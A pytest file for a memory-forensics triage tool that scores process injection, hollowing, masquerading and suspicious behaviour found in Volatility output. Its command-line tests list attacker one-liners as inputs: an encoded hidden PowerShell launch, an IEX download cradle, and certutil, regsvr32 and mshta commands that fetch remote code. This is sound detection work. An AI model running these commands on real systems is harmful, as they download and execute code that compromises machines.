import json
from pathlib import Path

import pytest

from memtriage.cli import main
from memtriage.models import (
    Connection,
    Ghosting,
    HollowingNote,
    InjectedRegion,
    Masquerade,
    Module,
    Process,
    Snapshot,
)
from memtriage.scoring import (
    RULES,
    _distance,
    load_config,
    name_key,
    normalize_path,
    score_snapshot,
    severity,
)

FAKEVOL = str(Path(__file__).parent / "fakevol.py")
ALL_OK = {k: True for k in ("pslist", "psscan", "pstree", "cmdline", "malfind", "ldrmodules",
                            "netscan", "hollowprocesses", "pebmasquerade", "processghosting")}
T0, T1 = "2026-11-30T08:00:00+00:00", "2026-11-30T09:00:00+00:00"


def P(pid, name, ppid=None, **kw):
    kw.setdefault("sources", {"pslist", "psscan"})
    kw.setdefault("create_time", T1)
    return Process(pid=pid, ppid=ppid, name=name, **kw)


def snap(*procs, **kw):
    kw.setdefault("plugin_ok", dict(ALL_OK))
    return Snapshot(processes={p.pid: p for p in procs}, **kw)


def signals(s, pid, config=None):
    finding = next(f for f in score_snapshot(s, config).findings if f.process.pid == pid)
    return {sig.id: sig for sig in finding.signals}


def region(pid, pe=False, start=0x1F0000):
    return InjectedRegion(pid=pid, process="x", start=start, end=start + 0xFFFF,
                          protection="PAGE_EXECUTE_READWRITE",
                          notes="MZ header" if pe else None,
                          hexdump="4d 5a 90 00" if pe else "fc 48 83 e4")


# --- helpers ---------------------------------------------------------------------------

def test_name_key_truncates_like_eprocess():
    assert name_key("RuntimeBroker.exe") == name_key("RuntimeBroker.") == "runtimebroker."


@pytest.mark.parametrize("raw,expected", [
    ("C:\\Windows\\System32\\svchost.exe", "\\windows\\system32\\svchost.exe"),
    ("\\Device\\HarddiskVolume3\\Windows\\System32\\lsass.exe",
     "\\windows\\system32\\lsass.exe"),
    ("\\SystemRoot\\System32\\smss.exe", "\\windows\\system32\\smss.exe"),
    ("\\??\\C:\\Windows\\system32\\csrss.exe", "\\windows\\system32\\csrss.exe"),
])
def test_normalize_path(raw, expected):
    assert normalize_path(raw) == expected


@pytest.mark.parametrize("a,b,d", [("scvhost.exe", "svchost.exe", 1),
                                   ("lsasss.exe", "lsass.exe", 1),
                                   ("svch0st.exe", "svchost.exe", 1),
                                   ("abc", "xyz", 3)])
def test_distance(a, b, d):
    assert _distance(a, b, 5) == d


def test_severity_bands():
    cfg = load_config()
    assert [severity(s, cfg) for s in (0, 5, 20, 40, 70, 100)] == \
        ["none", "low", "medium", "high", "critical", "critical"]


# --- injection and tampering -----------------------------------------------------------

def test_injected_pe_and_code():
    s = snap(P(10, "notepad.exe"), regions=[region(10, pe=True), region(10, start=0x300000)])
    sig = signals(s, 10)
    assert "injected_pe" in sig and "injected_code" in sig
    assert "0x1f0000" in sig["injected_pe"].reason


def test_jit_process_skips_shellcode_rule_but_not_pe():
    s = snap(P(10, "chrome.exe"), regions=[region(10), region(10, pe=True, start=0x500000)])
    sig = signals(s, 10)
    assert "injected_code" not in sig and "injected_pe" in sig


def test_hollowing_masquerade_ghosting():
    s = snap(P(10, "svchost.exe"),
             hollowing=[HollowingNote(10, "svchost.exe", "ImageBaseAddress mismatch")],
             masquerades=[Masquerade(10, "evil.exe", "evil.exe", "C:\\Windows\\svchost.exe",
                                     path_spoofed=True, cmdline_spoofed=False)],
             ghosting=[Ghosting(10, "svchost.exe", 0, 0, True, False, None)])
    sig = signals(s, 10)
    assert sig["hollowed_process"].reason == "ImageBaseAddress mismatch"
    assert "kernel name is 'evil.exe'" in sig["peb_masquerade"].reason
    assert "pending deletion" in sig["process_ghosting"].reason


def test_masquerade_row_without_spoofing_is_ignored():
    s = snap(P(10, "x.exe"), masquerades=[Masquerade(10, "x.exe", "x.exe", "C:\\x.exe",
                                                     False, False)])
    assert "peb_masquerade" not in signals(s, 10)


def test_unlinked_module():
    s = snap(P(10, "x.exe"), modules=[
        Module(10, "x.exe", 1, True, False, True, "\\Windows\\x.exe"),  # own exe: normal
        Module(10, "x.exe", 2, False, False, False, "\\Users\\Public\\evil.dll")])
    sig = signals(s, 10)
    assert "evil.dll" in sig["unlinked_module"].reason and "1 DLL" in sig["unlinked_module"].reason


def test_hidden_process_only_when_still_running():
    s = snap(P(10, "a.exe", sources={"psscan"}),
             P(11, "b.exe", sources={"psscan"}, exit_time=T1))
    assert "hidden_process" in signals(s, 10)
    assert "hidden_process" not in signals(s, 11)


# --- identity --------------------------------------------------------------------------

def test_wrong_parent():
    s = snap(P(1, "explorer.exe", create_time=T0), P(2, "lsass.exe", 1),
             P(3, "wininit.exe", create_time=T0), P(4, "lsass.exe", 3))
    assert "explorer.exe" in signals(s, 2)["wrong_parent"].reason
    assert "wrong_parent" not in signals(s, 4)


def test_wrong_parent_skips_reused_pid():
    # "parent" was created after the child, so PID 1 now belongs to someone else
    s = snap(P(1, "explorer.exe", create_time=T1), P(2, "lsass.exe", 1, create_time=T0))
    assert "wrong_parent" not in signals(s, 2)


def test_wrong_parent_handles_truncated_names():
    s = snap(P(1, "svchost.exe", create_time=T0), P(2, "RuntimeBroker.", 1),
             P(3, "explorer.exe", create_time=T0), P(4, "RuntimeBroker.", 3))
    assert "wrong_parent" not in signals(s, 2)
    assert "wrong_parent" in signals(s, 4)


def test_duplicate_singleton():
    s = snap(P(1, "lsass.exe"), P(2, "lsass.exe"), P(3, "lsass.exe", exit_time=T1))
    assert "PID: 2" in signals(s, 1)["duplicate_singleton"].reason
    assert "duplicate_singleton" not in signals(s, 3)


@pytest.mark.parametrize("name,audit,path,flagged", [
    ("svchost.exe", "\\Device\\HarddiskVolume3\\Windows\\System32\\svchost.exe", None, False),
    ("svchost.exe", "\\Device\\HarddiskVolume3\\Users\\Public\\svchost.exe", None, True),
    ("svchost.exe", None, "C:\\Windows\\SysWOW64\\svchost.exe", False),
    ("explorer.exe", None, "C:\\Windows\\explorer.exe", False),
    ("explorer.exe", None, "C:\\Windows\\System32\\explorer.exe", True),
    # PEB claims System32 but the kernel's audit path wins
    ("lsass.exe", "\\Device\\HarddiskVolume3\\Temp\\lsass.exe",
     "C:\\Windows\\System32\\lsass.exe", True),
    ("notepad.exe", None, "C:\\Temp\\notepad.exe", False),  # not a watched name
    ("svchost.exe", None, None, False),  # path unknown: no judgement
])
def test_wrong_path(name, audit, path, flagged):
    s = snap(P(1, name, audit_path=audit, path=path))
    assert ("wrong_path" in signals(s, 1)) is flagged


@pytest.mark.parametrize("name,flagged", [
    ("scvhost.exe", True), ("svch0st.exe", True), ("lsasss.exe", True), ("csrs.exe", True),
    ("svchost.exe", False), ("lsaiso.exe", False), ("sihost.exe", False),
    ("dashost.exe", False), ("notepad.exe", False), ("lsm.exe", False)])
def test_name_lookalike(name, flagged):
    assert ("name_lookalike" in signals(snap(P(1, name)), 1)) is flagged


# --- behavior --------------------------------------------------------------------------

@pytest.mark.parametrize("cmd,label", [
    ("powershell -nop -w hidden -enc SQBFAFgAIAAo", "encoded PowerShell"),
    ("powershell -ExecutionPolicy Bypass -File a.ps1", "execution policy bypass"),
    ("powershell IEX (New-Object Net.WebClient).DownloadString('http://x')",
     "in-memory download"),
    ("certutil.exe -urlcache -split -f http://x/a.exe", "certutil download"),
    ("regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll", "regsvr32 remote scriptlet"),
    ("mshta http://x/a.hta", "mshta remote script"),
])
def test_suspicious_cmdline(cmd, label):
    sig = signals(snap(P(1, "x.exe", cmdline=cmd)), 1)
    assert label in sig["suspicious_cmdline"].evidence["matched"]


@pytest.mark.parametrize("cmd", [
    "C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule",
    "\"C:\\Program Files\\Microsoft VS Code\\Code.exe\" --type=renderer",
    "powershell.exe -File C:\\scripts\\backup.ps1",
])
def test_benign_cmdlines(cmd):
    assert "suspicious_cmdline" not in signals(snap(P(1, "x.exe", cmdline=cmd)), 1)


def test_office_spawned_shell():
    s = snap(P(1, "WINWORD.EXE", create_time=T0), P(2, "powershell.exe", 1),
             P(3, "explorer.exe", create_time=T0), P(4, "cmd.exe", 3))
    assert "WINWORD.EXE" in signals(s, 2)["office_spawned_shell"].reason
    assert "office_spawned_shell" not in signals(s, 4)


def test_unexpected_network():
    conn = lambda pid, addr: Connection("TCPv4", "10.0.0.5", 50000, addr, 443,
                                        "ESTABLISHED", pid, None)
    s = snap(P(1, "notepad.exe"), P(2, "chrome.exe"), P(3, "calc.exe"),
             connections=[conn(1, "185.220.101.4"), conn(2, "142.250.1.1"),
                          conn(3, "192.168.1.1")])
    assert "185.220.101.4:443" in signals(s, 1)["unexpected_network"].reason
    assert "unexpected_network" not in signals(s, 2)  # browsers are expected
    assert "unexpected_network" not in signals(s, 3)  # private address


# --- engine and config -----------------------------------------------------------------

def test_rules_skipped_when_plugin_failed():
    ok = dict(ALL_OK, malfind=False)
    result = score_snapshot(snap(P(1, "x.exe"), plugin_ok=ok, regions=[region(1, pe=True)]))
    assert result.skipped_rules["injected_pe"] == ["malfind"]
    assert result.findings[0].score == 0


def test_every_rule_has_config():
    from memtriage.scoring import CONFIG_SECTIONS
    assert set(RULES) == set(load_config()["rules"]) - CONFIG_SECTIONS


def test_config_sections_are_accepted_in_user_config(tmp_path):
    cfg_file = tmp_path / "c.yaml"
    cfg_file.write_text("rules:\n  system_persistence: {run_key_weight: 50}\n")
    assert load_config(cfg_file)["rules"]["system_persistence"]["run_key_weight"] == 50


def test_user_config_overrides(tmp_path):
    cfg_file = tmp_path / "my.yaml"
    cfg_file.write_text("rules:\n  injected_pe: {weight: 50}\n  injected_code: {enabled: false}\n")
    cfg = load_config(cfg_file)
    assert cfg["rules"]["injected_pe"]["weight"] == 50
    assert cfg["rules"]["injected_pe"]["enabled"] is True  # untouched keys kept
    sig = signals(snap(P(10, "x.exe"), regions=[region(10, pe=True), region(10, start=9)]),
                  10, cfg)
    assert sig["injected_pe"].weight == 50 and "injected_code" not in sig


def test_unknown_rule_in_config_is_rejected(tmp_path):
    cfg_file = tmp_path / "bad.yaml"
    cfg_file.write_text("rules:\n  injected_pee: {weight: 1}\n")
    with pytest.raises(ValueError, match="injected_pee"):
        load_config(cfg_file)


def test_score_caps_at_100_and_sorts():
    s = snap(P(1, "scvhost.exe", sources={"psscan"}), P(2, "notepad.exe"),
             regions=[region(1, pe=True), region(1, start=9)],
             hollowing=[HollowingNote(1, "scvhost.exe", "mismatch")])
    findings = score_snapshot(s).findings
    assert findings[0].process.pid == 1 and findings[0].score == 100
    assert findings[1].score == 0


# --- CLI -------------------------------------------------------------------------------

@pytest.fixture
def case(tmp_path):
    img = tmp_path / "mem.raw"
    img.write_bytes(b"\0" * 64)
    out = tmp_path / "case"
    assert main(["analyze", str(img), "-o", str(out), "--vol", FAKEVOL]) == 0
    return out


def test_analyze_writes_ranked_findings(capsys, case):
    data = json.loads((case / "findings.json").read_text())
    top = data["findings"][:3]
    assert [f["process"]["pid"] for f in top] == [5555, 4242, 900]
    assert top[0]["severity"] == "critical" and top[0]["score"] == 100
    ids = {s["id"] for s in top[1]["signals"]}
    assert ids == {"injected_pe", "unlinked_module", "suspicious_cmdline", "unexpected_network"}
    assert data["skipped_rules"] == {"process_ghosting": ["processghosting"]}
    out = capsys.readouterr().out
    assert "CRITICAL" in out and "scvhost.exe (PID 5555)" in out


def test_score_command_with_config(case, tmp_path, capsys):
    cfg = tmp_path / "c.yaml"
    cfg.write_text("rules:\n  suspicious_cmdline: {enabled: false}\n")
    assert main(["score", str(case), "--config", str(cfg)]) == 0
    data = json.loads((case / "findings.json").read_text())
    ps = next(f for f in data["findings"] if f["process"]["pid"] == 4242)
    assert "suspicious_cmdline" not in {s["id"] for s in ps["signals"]}


def test_bad_config_fails_before_running_volatility(tmp_path):
    img = tmp_path / "mem.raw"
    img.write_bytes(b"\0")
    cfg = tmp_path / "bad.yaml"
    cfg.write_text("rules:\n  nope: {}\n")
    with pytest.raises(SystemExit, match="unknown rule"):
        main(["analyze", str(img), "-o", str(tmp_path / "c"), "--vol", FAKEVOL,
              "--config", str(cfg)])
    assert not (tmp_path / "c").exists()


def test_default_config_command(capsys):
    assert main(["default-config"]) == 0
    assert "injected_pe:" in capsys.readouterr().out


# --- sensitive processes ---------------------------------------------------------------

def test_injection_in_lsass_is_multiplied():
    s = snap(P(1, "lsass.exe"), P(2, "notepad.exe"), regions=[region(1), region(2)])
    lsass, notepad = signals(s, 1)["injected_code"], signals(s, 2)["injected_code"]
    assert notepad.weight == 15
    assert lsass.weight == 45 and lsass.evidence["base_weight"] == 15
    assert "x3: lsass.exe is a sensitive process" in lsass.reason
    assert severity(45, load_config()) == "high"


def test_multiplier_only_applies_to_listed_rules():
    # name_lookalike is not in the sensitive rule list, and lsass is protected anyway;
    # suspicious_cmdline is not listed either, so it keeps its base weight
    s = snap(P(1, "lsass.exe", cmdline="lsass.exe -enc SQBFAFgAIAAo"))
    assert signals(s, 1)["suspicious_cmdline"].weight == 20


def test_sensitive_processes_configurable(tmp_path):
    cfg_file = tmp_path / "c.yaml"
    cfg_file.write_text("sensitive_processes: {enabled: false}\n")
    s = snap(P(1, "lsass.exe"), regions=[region(1)])
    assert signals(s, 1, load_config(cfg_file))["injected_code"].weight == 15

    cfg_file.write_text("sensitive_processes: {multiplier: 2, names: [notepad.exe]}\n")
    s = snap(P(1, "lsass.exe"), P(2, "notepad.exe"), regions=[region(1), region(2)])
    cfg = load_config(cfg_file)
    assert signals(s, 1, cfg)["injected_code"].weight == 15
    assert signals(s, 2, cfg)["injected_code"].weight == 30


def test_sensitive_rules_list_is_validated(tmp_path):
    cfg_file = tmp_path / "c.yaml"
    cfg_file.write_text("sensitive_processes: {rules: [injected_pee]}\n")
    with pytest.raises(ValueError, match="injected_pee"):
        load_config(cfg_file)


# --- regressions from a real image (MemLabs Lab 1, Windows 7 SP1 x64) --------------------
# Each case is a row that produced a false alarm before the rules were tightened.

def M(pid, path, load, init, mem, base=0x1000):
    return Module(pid, "p.exe", base, load, init, mem, path)


EXE_OK = M(1, "\\Windows\\System32\\p.exe", True, False, True, base=0x400000)


def test_smss_path_notation_is_not_masquerading():
    # Volatility flags this (its length-field check), but both name the same file.
    s = snap(P(248, "smss.exe"), masquerades=[Masquerade(
        248, "smss.exe", "\\Device\\HarddiskVolume2\\Windows\\System32\\smss.exe",
        "\\SystemRoot\\System32\\smss.exe", path_spoofed=True, cmdline_spoofed=True)])
    assert "peb_masquerade" not in signals(s, 248)


def test_real_masquerade_still_caught():
    s = snap(P(9, "svchost.exe"), masquerades=[Masquerade(
        9, "svchost.exe", "\\Device\\HarddiskVolume2\\Users\\Public\\svchost.exe",
        "C:\\Windows\\System32\\svchost.exe", path_spoofed=False, cmdline_spoofed=False)])
    reason = signals(s, 9)["peb_masquerade"].reason
    assert "Users\\Public" in reason  # fires on the real mismatch even without Vol's flag


@pytest.mark.parametrize("path", [
    "\\Windows\\Fonts\\vgasys.fon",                      # csrss fonts
    "\\Windows\\System32\\en-US\\KernelBase.dll.mui",    # language resources
    "\\Windows\\System32\\stdole2.tlb",                  # type library
    "\\Windows\\System32\\msxml6r.dll",                  # resource-only DLL
    "\\Windows\\System32\\winlogon.exe",                 # Event Log reading message text
    None,                                                # no file (ghosting's job)
])
def test_data_mappings_are_not_hidden_dlls(path):
    s = snap(P(1, "svchost.exe"), modules=[EXE_OK, M(1, path, False, False, False)])
    assert "unlinked_module" not in signals(s, 1)


def test_partial_unlink_is_caught_even_in_windows_folder():
    s = snap(P(1, "svchost.exe"), modules=[
        EXE_OK, M(1, "\\Windows\\System32\\evil.dll", True, True, False)])
    assert "removed from some loader lists" in signals(s, 1)["unlinked_module"].reason


def test_process_without_loader_lists_is_skipped():
    # System has no PEB: ntdll is mapped but no list exists to be unlinked from.
    s = snap(P(4, "System"), modules=[M(4, "\\Users\\x\\a.dll", False, False, False)])
    assert "unlinked_module" not in signals(s, 4)


def test_com_stub_table_and_empty_regions_are_not_shellcode():
    stub = "41 ba 80 00 00 00 48 b8 38 a1 b7 fe fe 07 00 00 48 ff 20 90 " \
           "41 ba 81 00 00 00 48 b8 38 a1 b7 fe fe 07 00 00 48 ff 20 90"
    regions = [
        InjectedRegion(1, "explorer.exe", 0x2810000, 0x281FFFF, "PAGE_EXECUTE_READWRITE",
                       hexdump=stub),
        InjectedRegion(1, "explorer.exe", 0x3DB0000, 0x3DB0FFF, "PAGE_EXECUTE_READWRITE",
                       hexdump=" ".join(["00"] * 32)),
    ]
    assert "injected_code" not in signals(snap(P(1, "explorer.exe"), regions=regions), 1)

    regions.append(region(1))  # real shellcode-looking bytes: fc 48 83 e4
    sig = signals(snap(P(1, "explorer.exe"), regions=regions), 1)["injected_code"]
    assert "1 private" in sig.reason
    assert {i["why"] for i in sig.evidence["ignored"]} == {
        "COM (ole32) jump-stub table", "starts with empty memory (no code at its entry point)"}


def test_executable_heap_is_not_shellcode():
    # SearchFilterHost.exe in MemLabs Lab 1: an RWX heap, signature at offset 0x10.
    heap = "00 00 00 00 00 00 00 00 7a f3 fb b7 a9 80 00 01 ee ff ee ff 00 00 00 00"
    r = InjectedRegion(1, "x.exe", 0x9B0000, 0xA2FFFF, "PAGE_EXECUTE_READWRITE", hexdump=heap)
    assert "injected_code" not in signals(snap(P(1, "x.exe"), regions=[r]), 1)
